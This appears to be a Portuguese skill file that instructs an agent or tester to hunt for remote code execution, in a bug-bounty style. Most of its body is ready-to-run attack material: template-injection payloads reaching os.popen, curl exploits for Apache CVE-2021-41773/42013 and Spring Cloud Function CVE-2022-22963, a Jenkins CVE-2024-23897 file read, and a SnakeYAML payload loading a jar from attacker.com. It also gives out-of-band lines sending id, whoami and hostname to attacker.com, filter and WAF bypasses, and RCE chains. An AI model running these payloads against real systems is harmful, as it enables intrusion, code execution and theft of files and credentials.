---
name: hunt-rce
description: "Caça a execução remota (RCE): template injection, command injection, deserialization insegura, upload para webshell, dependency confusion, SSRF para serviços internos e path traversal. Use quando houver indícios de entrada que chegue a uma camada de execução."
---

# Caça a RCE

Use quando o alvo processar entrada controlada por um usuário em uma camada de execução: template engines, shell, YAML/XML, resolução de dependências, caminhos de arquivo em operações ou configurações administrativas.

## Sinais de superfície

### Padrões de URL

```
/management-console/*
/admin/settings/*
/api/v*/exec
/api/v*/run
/webhook/*
/_internal/*
/import?url=
/render?template=
/preview?format=
```

### Headers/stack

```
X-Powered-By: Express          # Node.js
X-Powered-By: Phusion Passenger
Server: nginx (ingress-nginx)  # Kubernetes
X-Runtime: Ruby                # Rails
Content-Type: application/yaml # SnakeYAML / Psych
```

### Padrões em JS

```javascript
fetch('/api/exec', {method:'POST', body: cmd})
eval(userInput)
new Function(userInput)
```

## Metodologia passo a passo

1. Mapear todos os contextos de execução.
2. Enumerar painéis admin/management.
3. Testar template injection: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `*{7*7}`.
4. Testar YAML/XML/serialização insegura.
5. Verificar dependency confusion em pacotes internos.
6. Testar path traversal em operações de arquivo.
7. Auditar superfícies Kubernetes/cloud-native.
8. Testar OAuth redirect / URL scheme handlers.
9. Confirmar com callback out-of-band (interactsh, canarytoken).
10. Escalar privilégios encadeando primitivos.

## Probes principais

### Template injection

```
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}
{{'7'*7}}
{{config}}
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}
```

### Apache path traversal (CVE-2021-41773/42013)

```bash
curl --path-as-is "http://alvo/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
curl --path-as-is -X POST -d "echo Content-Type: text/plain; echo; id" "http://alvo/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

### Spring Cloud Function SpEL (CVE-2022-22963)

```bash
curl -X POST http://alvo:8080/functionRouter \
  -H "Content-Type: text/plain" \
  -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})' \
  --data "x"
```

### SnakeYAML

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
```

### Jenkins args4j (CVE-2024-23897)

```bash
java -jar jenkins-cli.jar -s http://alvo:8080/ -http help 1 @/etc/passwd
java -jar jenkins-cli.jar -s http://alvo:8080/ -http connect-node @/etc/passwd
```

### Kubernetes API exposto

```bash
curl -sk https://ALVO:6443/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"
```

### Confirmação OOB

```bash
curl "http://$(id | base64).SEU_INTERACTSH/"
nslookup $(whoami).attacker.com
wget http://attacker.com/$(hostname)
```

## Bypasses comuns

### Filtro de metacaracteres

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
$'\x63\x61\x74' /etc/passwd
```

### Traversal

```
..%2F
%2e%2e%2f
..%c0%af
%252e%252e%252f
../../etc/passwd%00.jpg
```

### WAF bloqueando exec/system

```ruby
send(:system, "id")
method(:exec).call("id")
Kernel.send(:`, "id")
```

## Validação antes de reportar

Responda:

1. **O que o atacante consegue fazer agora?** (`id`, callback DNS/HTTP, escrita de arquivo, leitura de `/etc/passwd`).
2. **O que a vítima perde?** (código fonte, credenciais, movimento lateral, supply chain).
3. **Reproduz em 10 minutos?** (um comando curl, um arquivo payload, um listener).

## Cadeias clássicas

- SSRF → metadados cloud → IAM role → Lambda invoke → RCE.
- SQLi → Postgres `COPY FROM PROGRAM` → RCE no host do banco.
- Upload → path traversal no filename → webshell.
- Prototype pollution → `child_process.spawn` → Node RCE.
- XXE → PHP `expect://` → RCE.

## Relacionadas

- `hunt-ssti` — template injection.
- `hunt-file-upload` — upload para RCE.
- `hunt-ssrf` — SSRF para serviços internos.
- `hunt-sqli` — SQLi para RCE via DB.
